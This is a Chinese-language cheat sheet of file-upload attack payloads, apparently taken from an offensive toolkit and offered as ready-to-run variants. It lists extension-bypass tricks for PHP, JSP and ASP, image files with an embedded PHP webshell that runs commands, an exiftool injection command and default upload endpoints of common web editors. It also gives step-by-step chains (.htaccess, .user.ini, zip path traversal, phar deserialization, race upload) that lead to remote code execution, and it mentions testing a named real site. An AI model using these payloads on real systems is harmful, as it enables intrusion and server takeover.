# payload 原文 · upload-attacks

> 来源：DJ 原包 upload-attacks.md，代码块原样搬入（22 块 / 63 行）。
> 用法：`payload形态库.md` 讲形态分类；本文件给**可直接跑的具体变体**。不要通读，按需 grep。


## 一、上传成功率公式

```text
成功率 = (1 - 后端校验维度) × 解析技巧命中 × 路径可访问性
```


## 2.1 PHP 后缀

```text
.php .php3 .php4 .php5 .php7 .phtml .pht .phar .phps
.PHP .Php .pHP5                    # 大小写
.php.jpg .php;.jpg .php%00.jpg     # 分号 / 空字节
.php/. .php\.\. .php${IFS}         # 后缀拼接
.pHp3 .phtmL                       # 混合大小写
.pht                               # Apache mime 配置
.phar                              # phar 反序列化触发
.inc                               # PHP include
.hphp                              # 特定配置
```


## 2.2 JSP 后缀

```text
.jsp .jspx .jspf .jspa .jsw .jsv .jtml
.JSP .Jsp
.jsp.jpg .jsp;.jpg
```


## 2.3 ASP / ASPX 后缀

```text
.asp .aspx .asa .cer .ashx .asmx .asax .ascx .cdx .cer .htr
.ASP .Asp
.asp;.jpg .asa;.jpg
```


## 2.4 其他可执行后缀

```text
.cgi .pl .py .rb .sh .exe .bat .cmd .war .jar
```


## 4.1 GIF89a 头（最常用）

```text
GIF89a
<?php system($_GET['c']); ?>
```


## 4.2 JPG 头

```text
\xFF\xD8\xFF\xE0...
<?php system($_GET['c']); ?>
```


## 4.3 PNG 头

```text
\x89PNG\r\n\x1a\n...
<?php system($_GET['c']); ?>
```


## 4.4 EXIF 注入

```bash
exiftool -Comment='<?php system($_GET["c"]); ?>' evil.jpg
# 后端读取 EXIF 时触发
```


## 6.1 CKEditor

```text
/ckeditor/samples/index.html       # 默认示例页
/ckeditor/config.js                # 配置文件
/upload.php?type=Files             # 上传入口
```


## 6.2 UEditor（百度）

```text
/controller.php?action=catchimage  # SSRF
/controller.php?action=uploadfile  # 文件上传
# .NET 版本存在 SSRF + 任意文件上传
```


## 6.3 KindEditor（参考 jyzx.jyu.edu.cn 教训）

```text
/kindeditor/php/upload_json.php    # 上传接口
/kindeditor/php/file_manager_json.php  # 文件管理
# CVE-2017-1001003 XSS
# 后缀白名单校验（13 种绕过全部失败，参考 jyzx 测试）
```


## 6.4 wangEditor

```text
/wangEditor/upload                 # 默认上传
```


## 6.5 FCKeditor（老版）

```text
/fckeditor/editor/filemanager/connectors/php/connector.php?Command=FileUpload
# 漏洞：CreateFolder 路径穿越 / FileUpload 后缀绕过
```


## 6.6 TinyMCE

```text
/tinymce/plugins/filemanager/dialog.php
```


## 7.1 双扩展名 + Apache 多扩展名解析

```bash
# 1. 上传 evil.php.jpg（内容是 PHP webshell）
# 2. Apache 找不到 .jpg handler → 回退到 .php → 执行
# 3. 访问 /uploads/evil.php.jpg → RCE
```


## 7.2 .htaccess 上传 + 任意后缀执行

```bash
# 1. 上传 .htaccess
AddType application/x-httpd-php .jpg
# 2. 上传 evil.jpg（内容是 PHP webshell）
# 3. 访问 /uploads/evil.jpg → 按 PHP 解析 → RCE
```


## 7.3 .user.ini 上传（PHP-FPM）

```bash
# 1. 上传 .user.ini
auto_prepend_file=evil.jpg
# 2. 上传 evil.jpg（内容是 PHP webshell）
# 3. 访问同目录下任意 .php → 自动 prepend evil.jpg → RCE
```


## 7.4 ZIP 上传 + 解压路径穿越

```bash
# 1. 构造 evil.zip，内含 ../../../var/www/html/shell.php
# 2. 上传 evil.zip
# 3. 触发解压 → shell.php 写入 web 目录
```


## 7.5 phar 上传 + 反序列化触发

```bash
# 1. 用 phpggc 生成 phar 文件
# 2. 改后缀为 .jpg 上传
# 3. 触发 phar:// 协议（任何文件操作函数）→ 反序列化 RCE
```


## 7.6 图片马 + 文件包含

```bash
# 1. 制作图片马
copy normal.jpg/b + shell.php/a evil.jpg
# 2. 上传 evil.jpg
# 3. 触发文件包含 ?file=uploads/evil.jpg → PHP 解析图片内 PHP 代码
```


## 7.7 竞争上传

```bash
# 1. 后端先保存文件再校验（先存后删）
# 2. 高并发上传 + 高并发访问
# 3. 在校验删除之前访问到 webshell → 执行
```
